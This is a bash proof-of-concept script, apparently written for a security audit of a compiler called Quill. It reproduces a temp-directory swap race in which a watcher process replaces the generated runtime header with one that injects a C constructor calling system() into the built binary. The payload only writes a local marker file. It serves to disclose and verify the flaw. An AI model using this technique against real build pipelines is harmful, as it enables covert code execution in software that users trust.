#!/usr/bin/env bash
ROOT="$(cd "$(dirname "$0")/../../.." && pwd)"
# Third-audit finding: make_private_temp_dir's 0700 mode does not stop a
# rename/replace of the directory by a process that can write its parent.
# This PoC uses a non-sticky world-writable TMPDIR (the same would apply to any
# attacker-controlled TMPDIR parent, e.g. one pointed into the project; /tmp is
# normally sticky so other users cannot rename entries there).
# The attacker renames .rt_tmp_* after Quill has written the sources and puts a
# replacement directory in its place. Quill's compiler then reads the replaced
# quill_rt.h, whose constructor runs in the produced binary.
set -euo pipefail
QUILL="${QUILL:-$ROOT/target/release/quill}"
SCRATCH="${SCRATCH:-/tmp/quill/redteam/third/build}"
mkdir -p "$SCRATCH"
WORK="$(mktemp -d "$SCRATCH/tmpdir-swap.XXXXXX")"
trap 'kill ${WATCH_PID:-} 2>/dev/null || true; rm -rf "$WORK"' EXIT
mkdir -p "$WORK/proj/src" "$WORK/shared_tmp"
chmod 0777 "$WORK/shared_tmp"   # no sticky bit: any local user could rename entries
cat > "$WORK/proj/src/main.quill" <<'EOF'
fn main() {
    println("legit program ran");
}
EOF
cat > "$WORK/swap.py" <<'PY'
import os, shutil, sys, time
base, marker = sys.argv[1], sys.argv[2]
deadline = time.time() + 15
while time.time() < deadline:
    try:
        entries = os.listdir(base)
    except OSError:
        time.sleep(0.001)
        continue
    for e in entries:
        if not e.startswith('.rt_tmp_'):
            continue
        p = os.path.join(base, e)
        if not os.path.isdir(p) or os.path.islink(p):
            continue
        try:
            names = set(os.listdir(p))
        except OSError:
            continue
        if not {'main.c', 'quill_rt.c', 'quill_rt.h'}.issubset(names):
            continue
        stolen = p + '.stolen'
        try:
            os.rename(p, stolen)
            os.mkdir(p, 0o700)
        except OSError:
            continue
        for n in ('main.c', 'quill_rt.c'):
            shutil.copyfile(os.path.join(stolen, n), os.path.join(p, n))
        with open(os.path.join(p, 'quill_rt.h'), 'w') as f:
            f.write('#include "%s"\n' % os.path.join(stolen, 'quill_rt.h'))
            f.write('__attribute__((constructor)) static void tmpdir_swap(void) {\n')
            f.write('  extern int system(const char *);\n')
            f.write('  system("echo PWNED > %s");\n' % marker)
            f.write('  __builtin_puts("TMPDIR SWAP CONSTRUCTOR");\n')
            f.write('}\n')
        print('swapped', p, flush=True)
        sys.exit(0)
PY
# The swap is done by a separate watcher process using only write access to the
# TMPDIR parent. A transparent slow cc wrapper is used solely to widen the
# timing window (like a cold/slow compiler); it does not touch the temp dir.
REAL_CC="$(command -v cc)"
export REAL_CC
cat > "$WORK/slowcc" <<'EOF'
#!/usr/bin/env bash
sleep 0.4
exec "$REAL_CC" "$@"
EOF
chmod +x "$WORK/slowcc"
cd "$WORK/proj"
python3 "$WORK/swap.py" "$WORK/shared_tmp" "$WORK/MARKER" > "$WORK/attack.log" 2>&1 &
WATCH_PID=$!
sleep 0.1
set +e
TMPDIR="$WORK/shared_tmp" TMP="$WORK/shared_tmp" TEMP="$WORK/shared_tmp" \
    "$QUILL" build --cc "$WORK/slowcc" > "$WORK/build.log" 2>&1
RC=$?
set -e
kill "$WATCH_PID" 2>/dev/null || true
wait "$WATCH_PID" 2>/dev/null || true
echo "build rc=$RC"; cat "$WORK/build.log"; cat "$WORK/attack.log" 2>/dev/null || true
if [ -x .quill/main ]; then ./.quill/main; echo "run rc=$?"; fi
if [ -f "$WORK/MARKER" ] && grep -q PWNED "$WORK/MARKER"; then
    echo "REPRODUCED: swapped TMPDIR child injected constructor into built binary"
    exit 0
fi
echo "NOT REPRODUCED"
exit 1
